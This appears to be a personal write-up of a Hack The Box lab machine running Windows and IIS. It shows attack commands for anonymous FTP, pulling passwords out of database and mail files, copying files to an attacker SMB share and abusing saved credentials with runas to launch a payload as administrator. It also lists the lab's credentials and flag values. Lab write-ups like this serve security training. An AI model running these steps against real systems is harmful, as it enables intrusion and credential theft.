# Enumeration

| Property              | Value             |
| --------------------- | ----------------- |
| IP                    | 10.10.10.98       |
| OS family             | Windows           |
| Ports                 |                   |
| Domain                |                   |
| Hostname              |                   |
| Web server            | Microsoft-IIS/7.5 |
| Web server language   |                   |
| Web server frameworks |                   |

## Foothold
Initial enumeration
- Interesting ports: 21, 23, 80

HTTP
- Index says LON-MC6 -> Google to find an article about "MS09-042: Vulnerability in Telnet could allow remote code execution"
- ferox finds /aspnet_client and /aspnet_client/system_web
- Maybe public exploits
	- LON-MC6 -> anything related to this and telnet
	- IIS 7.5 exploit
	- aspnet_client/system_web exploit

Commands
```bash
ftp anonymous@$ip  # Got some files, can maybe find user names or creds
sudo apt install mdbtools
mdb-tables backup.mdb
for t in $(grep -i user mdb_tables.txt); do mdb-export ftpfiles/backup.mdb $t; done
# Found creds, can maybe use them to unzip the file -> access4u@security works
7z x Access\ Control.zip
sudo apt install pst-utils
readpst Access\ Control.pst
cat Access\ Control.pst  # Finds creds security:4Cc3ssC0ntr0ller. Mail is to security@accesscontrolsystems.com, so maybe we can add that domain

fd -i iis /usr/share/seclists
fd -i asp /usr/share/seclists
feroxbuster --url http://$ip/aspnet_client/system_web --wordlist /usr/share/seclists/Discovery/Web-Content/Web-Servers/IIS-systemweb.txt  # Finds version 4_0_30319

telnet $ip  # Authenticate as security:4Cc3ssC0ntr0ller
```

## Privilege escalation

| Property       | Value                                                 |
| -------------- | ----------------------------------------------------- |
| Internal ports | 135,139,445                                           |
| Processes      |                                                       |
| Architecture   | x64                                                   |
| Kernel version | 6.1.7600 N/A Build 7600                               |
| OS name        | Windows_NT: Microsoft Windows Server 2008 R2 Standard |
| Mounts         |                                                       |
| Hostname       | ACCESS                                                |

Logged in as `security`
- Found directory C:\temp
	- Want to check the files locally, so maybe we can move them to the FTP server or web server
- Local SMB port open: check `net share` but don't find anything interesting
	- `dir \\localhost\ADMIN$` does list the shares of the file though
- C:\ZKTeco also stands out -> ZKAccess3.5 dir gives us the version -> `sspl zkteco` finds a privesc vulnerability for 3.5.3
- Find a `.lnk` file in C:\Users\Public\Desktop that uses runas

Commands
```bash
net user  # Finds the `engineer` user
dir C:\temp

impacket-smbserver -smb2support smb /home/kali/smbhome  # On kali
copy $file_name \\10.10.14.1\smb  # In C:\temp for all files

rg -i pass  # Finds SQL Server auth creds sa:htrcy@HXeryNJCTRHcnb45CJRY
# Also found sysdba:masterkey
# The README file mentions an executable which has 

sspl zkteco  # windows/local/40323.txt

# Exploiting saved creds with runas
cmdkey /list
runas /env /noprofile /savecred /user:ACCESS\administrator "C:\ZKTeco\ZKAccess3.5\revy.exe"
```
# Data
Users

| Username | Password            | Hash | Email | Comments |
| -------- | ------------------- | ---- | ----- | -------- |
| security | `4Cc3ssC0ntr0ller`  |      |       |          |
| engineer | `access4u@security` |      |       |          |
|          |                     |      |       |          |

Database tables for database `placeholder`

| Table | Columns |
| ----- | ------- |
|       |         |

# Exploitation commands
```bash
```

# Flags

| user.txt | 6d479baa519e85f98dc16ededc030cad |
| -------- | -------------------------------- |
| root.txt | 65cfa152bbee2d47379137a6a2a6cbd0 |
# Lessons learned
Misc
- Maybe install `DBeaver` to browse misc database files that you find in shares
- `telnet` is an attack surface for when you have creds
- On Windows, have a cmd.exe and powershell.exe command ready to find all files in user directories, including Public/Desktop, Documents, etc.
- Add cmdkey /list and runas exploitation to list of Windows enum
	- TODO: Base windows enum on winpeas or seatbelt list of enumeration options
